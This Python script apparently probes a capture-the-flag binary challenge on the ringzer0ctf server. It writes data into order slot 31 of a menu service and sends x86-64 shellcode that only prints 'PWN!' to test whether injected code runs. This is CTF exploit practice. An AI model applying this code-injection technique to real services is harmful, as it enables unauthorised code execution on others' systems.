#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235
SC64 = (
    b"\x6a\x01\x58\x6a\x01\x5f\x68\x50\x57\x4e\x21\x48\x89\xe6"
    b"\x6a\x04\x5a\x0f\x05\x6a\x3c\x58\x31\xff\x0f\x05"
)


def rec(sock, marker=None, timeout=2.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + timeout
    while time.time() < end and (marker is None or marker not in out):
        try:
            d = sock.recv(8192)
            if not d:
                return out + b"[EOF]"
            out += d
        except BlockingIOError:
            time.sleep(0.005)
    sock.setblocking(True)
    return out


def update(sock, idx, data):
    sock.sendall(b"3\n")
    rec(sock, b"Order ID:")
    sock.sendall(str(idx).encode() + b"\n")
    rec(sock, b"Order information:")
    sock.sendall(data + b"\n")
    return rec(sock, b"Your option:")


def trial(label, data, actions):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        rec(s, b"Your option:")
        out = update(s, 31, data)
        print(f"===== {label} after update =====")
        print(out.decode("latin1", "replace").replace("\n", "\\n"))
        for a in actions:
            s.sendall(a.encode() + b"\n")
            out = rec(s, b"Your option:", 2.0)
            print(f">>> {a}")
            print(out.decode("latin1", "replace").replace("\n", "\\n"))


trial("ascii", b"ABCDEFGH", ["1", "2", "X", "4"])
trial("x64", SC64, ["4"])
